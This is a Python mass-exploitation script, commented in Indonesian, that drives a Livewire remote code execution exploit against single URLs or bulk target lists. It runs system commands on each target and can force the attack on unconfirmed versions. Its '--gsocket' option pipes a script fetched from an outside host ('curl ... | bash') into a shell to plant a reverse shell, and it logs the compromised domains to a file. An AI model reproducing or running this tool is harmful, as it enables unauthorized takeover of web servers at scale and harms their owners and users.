#!/usr/bin/env python3

import argparse
import warnings
import re
from urllib.parse import urlparse
warnings.filterwarnings("ignore")

from exploit.exploit_appkey import ExploitWithAppKey
from exploit.exploit_wappkey import ExploitWithoutAppKey

def _fix_url(url):
    """Menambahkan http:// jika URL tidak memiliki skema (http/https)."""
    if not url.startswith(('http://', 'https://')):
        print(f"[!] URL '{url}' tidak memiliki skema, mencoba dengan 'http://{url}'")
        return 'http://' + url
    return url

def run_exploit(url, args, extra_param=None):
    """Fungsi pembantu biar ga duplikat kode banyak"""
    
    # --- PERUBAAN DIMULAI DI SINI ---
    
    # Jalankan eksploitasi utama (misalnya 'id')
    main_exploit = ExploitWithAppKey if args.app_key is not None else ExploitWithoutAppKey
    exploit = main_exploit(
        url, args.debug, args.function, args.param,
        args.headers, args.proxy, args.app_key if args.app_key is not None else args.check, args.force
    )
    main_result = exploit.run()

    # Jika ada payload tambahan (gsocket), jalankan dan KEMBALIKAN hasilnya
    if extra_param:
        print(f"\n[*] Sending additional payload to {url}: {extra_param}")
        extra_exploit = main_exploit(
            url, args.debug, args.function, extra_param,
            args.headers, args.proxy, args.app_key if args.app_key is not None else args.check, args.force
        )
        extra_result = extra_exploit.run()
        # Prioritaskan hasil dari payload tambahan untuk di-log
        return extra_result
    
    # Jika tidak ada payload tambahan, kembalikan hasil dari eksploitasi utama
    return main_result


def main():
    parser = argparse.ArgumentParser(description="Livewire exploit tool (with bulk support)")
    
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("-u", "--url", help="Single target URL")
    group.add_argument("-l", "--list", help="File containing list of URLs (one per line)")

    parser.add_argument("-f", "--function", help="Function to execute (default: system)", default="system")
    parser.add_argument("-p", "--param", help="Param for function (default: id)", default="id")
    parser.add_argument("-H", "--headers", help="Headers to add (format: Key:Value)", action="append")
    parser.add_argument("-P", "--proxy", help="Proxy URL for requests", default=None)
    parser.add_argument("-a", "--app-key", help="APP_KEY to sign snapshot", default=None)
    parser.add_argument("-d", "--debug", help="Enable debug output", action="store_true")
    parser.add_argument("-F", "--force", help="Force exploit even if version not vulnerable", action="store_true")
    parser.add_argument("-c", "--check", help="Only check vulnerability (no appkey mode only)", action="store_true")
    
    parser.add_argument("--gsocket", help="Add gsocket reverse shell payload", action="store_true")
    parser.add_argument("--extra-payload", help="Custom additional payload to execute", default=None)
    
    parser.add_argument("-o", "--output-file", help="File to save vulnerable targets with full gsocket output")

    args = parser.parse_args()

    extra_param = None
    if args.gsocket:
        extra_param = 'cd /tmp; curl https://localroot.sbs/x.txt | bash'
    elif args.extra_payload:
        extra_param = args.extra_payload

    headers = {}
    if args.headers:
        for h in args.headers:
            if ':' in h:
                k, v = h.split(':', 1)
                headers[k.strip()] = v.strip()

    if args.list:
        try:
            with open(args.list, 'r') as f:
                urls = [line.strip() for line in f if line.strip() and not line.startswith('#')]
            
            print(f"[*] Loaded {len(urls)} URLs from {args.list}")
            print("[*] Starting bulk exploit...\n")
            
            for i, raw_url in enumerate(urls, 1):
                url = _fix_url(raw_url)
                print(f"[{i}/{len(urls)}] Targeting → {url}")
                
                # Tangkap output yang sudah dikoreksi
                gsocket_output = run_exploit(url, args, extra_param)
                
                # Jika output berhasil didapat dan file output ditentukan, tulis ke file
                if gsocket_output and args.output_file:
                    try:
                        domain = urlparse(url).netloc
                        lines = gsocket_output.splitlines()
                        
                        if lines:
                            lines[0] = f"{domain} | {lines[0]}"
                        else:
                            lines = [f"{domain} | {gsocket_output}"]

                        log_entry = "\n".join(lines) + "\n" + "-"*60 + "\n"
                        
                        with open(args.output_file, 'a') as f:
                            f.write(log_entry)
                        print(f"[+] Full gsocket output logged to {args.output_file}")
                    except IOError as e:
                        print(f"[-] Could not write to output file: {e}")
                
                print("-" * 60)
                
        except FileNotFoundError:
            print(f"[-] File not found: {args.list}")
            return
        except Exception as e:
            print(f"[-] Error reading file: {e}")
            return
            
    else:
        url = _fix_url(args.url)
        print(f"[*] Targeting → {url}")
        
        gsocket_output = run_exploit(url, args, extra_param)

        if gsocket_output and args.output_file:
            try:
                domain = urlparse(url).netloc
                lines = gsocket_output.splitlines()
                
                if lines:
                    lines[0] = f"{domain} | {lines[0]}"
                else:
                    lines = [f"{domain} | {gsocket_output}"]

                log_entry = "\n".join(lines) + "\n" + "-"*60 + "\n"
                
                with open(args.output_file, 'a') as f:
                    f.write(log_entry)
                print(f"[+] Full gsocket output logged to {args.output_file}")
            except IOError as e:
                print(f"[-] Could not write to output file: {e}")

    print("\n[*] All done.")


if __name__ == "__main__":
    main()